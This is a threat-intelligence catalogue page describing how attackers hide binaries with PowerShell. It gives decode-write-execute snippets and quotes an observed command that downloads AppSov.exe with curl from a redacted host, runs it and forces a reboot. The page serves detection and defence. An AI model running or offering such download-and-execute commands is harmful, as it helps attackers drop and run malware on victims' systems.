[Catalogue](../README.md) / [Threat vectors](README.md)

# Obfuscate binaries through PowerShell commands

*Threat vector · `threat::1.0` · version 1 · modified 2025-06-18 · TLP:CLEAR*

Obfuscating binaries through PowerShell commands is a technique
used to make it difficult for reverse engineers, malware analysts,
or security researchers to understand the purpose and behavior of
a binary or script. This is often used by attackers to evade
detection and analysis.  

### Some of the methods for binary obfuscation

- ConvertTo-Base64: Converts a string to a Base64-encoded string.
- Compress-Archive: Compresses a file or folder using Gzip.
- Invoke-Expression: Executes a string as a PowerShell expression,
allowing for dynamic code execution.
- Add-Type: Loads a .NET assembly, which can be used to execute
code dynamically.
- Reflection.Assembly: Loads a .NET assembly using reflection.

For more information, an examples are given in the ref [2], [3], [4].

### A process for base64 encoded binary 

Usually a base64 encoded binary dropped to a computer is achieved
via a sequence of PowerShell (PS) commands.

An example for such pattern is represented in several steps below:

1. Base64 encoding

Like a first step, a binary (an executable file, for instance) is encoded 
in base64. This encoding scheme is used to represent binary data in an ASCII
string format. This is often done to bypass security controls that might
block or inspect binary data but allow text.

2. Dropping the encoded binary

The base64 encoded string is then "dropped" onto the target computer.
This could be done through various means, such as being embedded in a script,
sent via email, or included in a malicious document that executes PowerShell
commands when opened.

3. Decoding the binary in PowerShell

Once the encoded string is on the target system, PowerShell can be used to
decode it. The [System.Convert]::FromBase64String() method in PowerShell is
used for this purpose.

Example for PowerShell obfuscation code

```
encodedString = "YOUR_BASE64_ENCODED_STRING_HERE"
$decodedBytes = [System.Convert]::FromBase64String($encodedString)
```

4. Saving the decoded Binary to a file

After decoding, the binary needs to be saved to a file. This can
be done using the [System.IO.File]::WriteAllBytes() method:

```
$path = "C:\Path\To\Save\YourFile.exe"
[System.IO.File]::WriteAllBytes($path, $decodedBytes)

```
5. Executing the binary

Finally, the saved binary can be executed. One of the methods in which
the threat actors can do this is directly from PowerShell or through
other means such as creating a shortcut or using other scripts.

Example:

```
Start-Process -FilePath $path
```

 Another example for binary obfuscation through PowerShell commands
 is shown in Chinese-linked cluster threat actor campaign ref [1].  
 
 The threat actor group is observed to obfuscate binaries (in particular
 AppSov.exe) using PowerShell commands.  

 The threat actor deployed AppSov.exe by executing a PowerShell command
 that performs the following actions:

 - A threat actor downloads a binary file named from a remote endpoint
 using the utility curl.exe
 - After they save the downloaded file as `AppSov.exe` in the
 `C:\ProgramData\` directory.
 - Launches the executable using the `Start-Process` PowerShell command.
 - System reboot after some period of time. ref [1].      

 An example for used command:

 ```
 sleep 60;curl.exe -o c:\programdata\AppSov.EXE http://[REDACTED]/dompdf/x.dat;start-process c:\programdata\AppSov.EXE;sleep 1800;shutdown.exe -r -t 1 -f;
 
 ```

| Property | Value |
| --- | --- |
| Criticality | Medium |
| Severity | Moderate incident |
| Kill chain | Defense Evasion |
| Surface | Windows, Customer Support, Windows::Desktop |
| ATT&CK | [`T1190`](https://attack.mitre.org/techniques/T1190) Exploit Public-Facing Application<br>[`T1027.013`](https://attack.mitre.org/techniques/T1027/013) Obfuscated Files or Information: Encrypted/Encoded File<br>[`T1027.002`](https://attack.mitre.org/techniques/T1027/002) Obfuscated Files or Information: Software Packing<br>[`T1059.001`](https://attack.mitre.org/techniques/T1059/001) Command and Scripting Interpreter: PowerShell |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [ATT&CK techniques](#attck-techniques) · [References](#references) · [Metadata](#metadata)

## Assessment

**Criticality: Medium**. A Medium priority incident may affect public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** A threat actor needs an initially compromised end-point. 
Example: A threat actor is using Operational Relay Box (ORB)
network to gain an initial foothold and access to the victim's
environment ref [1].

**Kill chain** (phase 7 of 18, stage Initial Foothold): … Exploitation → Persistence → **Defense Evasion** → Command & Control → Pivoting …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion<br>this threat"])
        kc8(["Command & Control"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc7 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc7 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Moderate incident | A cyber attack on a small organisation, or which poses a considerable risk to a medium-sized organisation, or preliminary indications of cyber activity against a large organisation or the government. |
| Impact | Impairement<br>Business disruption<br>Lose Capabilities | Incapacitation of a particular key system that will cause disruptions in day-to-day operations, and eventually service delivery.<br>Business disruption<br>Vector execution will remove key functions to the organization, which will not be easily circumvented. Most day-to-day is heavily impaired, but processes can reorganize at a loss. |
| Leverage | Infrastructure Compromise<br>Elevation of privilege<br>Information Disclosure<br>Tampering | The compromised target is likely to be used to further expand the sphere of influence of the attacker and allow more potent vectors to be executed.<br>Capacity to augment leverage over the target system by upgrading the compromised access rights<br>Threat action intending to read a file that one was not granted access to, or to read data in transit.<br>Threat action intending to maliciously change or modify persistent data, such as records in a database, and the alteration of data in transit between two computers over an open network, such as the Internet. |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Defense Evasion | Techniques an attacker may specifically use for evading detection or avoiding other defenses. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| Customer Support | Customer support and helpdesk platforms |
| Windows::Desktop | Microsoft Windows desktop editions |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1190`](https://attack.mitre.org/techniques/T1190) | Exploit Public-Facing Application | Initial Access | *No rule* | Adversaries may attempt to exploit a weakness in an Internet-facing host or system to initially access a network. |
| [`T1059.001`](https://attack.mitre.org/techniques/T1059/001) | Command and Scripting Interpreter: PowerShell | Execution | [RBA_RR - WIN base64 encoded powershell payload](../rules/rba-rr-win-base64-encoded-powershell-payload.md) | Adversaries may abuse PowerShell commands and scripts for execution. |
| [`T1027.002`](https://attack.mitre.org/techniques/T1027/002) | Obfuscated Files or Information: Software Packing | Stealth | *No rule* | Adversaries may perform software packing or virtual machine software protection to conceal their code. |
| [`T1027.013`](https://attack.mitre.org/techniques/T1027/013) | Obfuscated Files or Information: Encrypted/Encoded File | Stealth | *No rule* | Adversaries may encrypt or encode files to obfuscate strings, bytes, and other specific patterns to impede detection. |

## References

| Kind | Key | Reference |
| --- | --- | --- |
| Public | 1 | [https://www.sentinelone.com/labs/follow-the-smoke-china-nexus-threat-actors-hammer-at-the-doors-of-top-tier-targets](https://www.sentinelone.com/labs/follow-the-smoke-china-nexus-threat-actors-hammer-at-the-doors-of-top-tier-targets) |
| Public | 2 | [https://convert.readthedocs.io/en/latest/functions/ConvertTo-Base64](https://convert.readthedocs.io/en/latest/functions/ConvertTo-Base64) |
| Public | 3 | [https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5) |
| Public | 4 | [https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/add-type?view=powershell-7.5](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/add-type?view=powershell-7.5) |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `a3df7d01-5fd9-4522-8eaf-f28895046b7d` |
| Schema | `threat::1.0` |
| Version | `1` |
| Created | `2025-06-12` |
| Modified | `2025-06-18` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
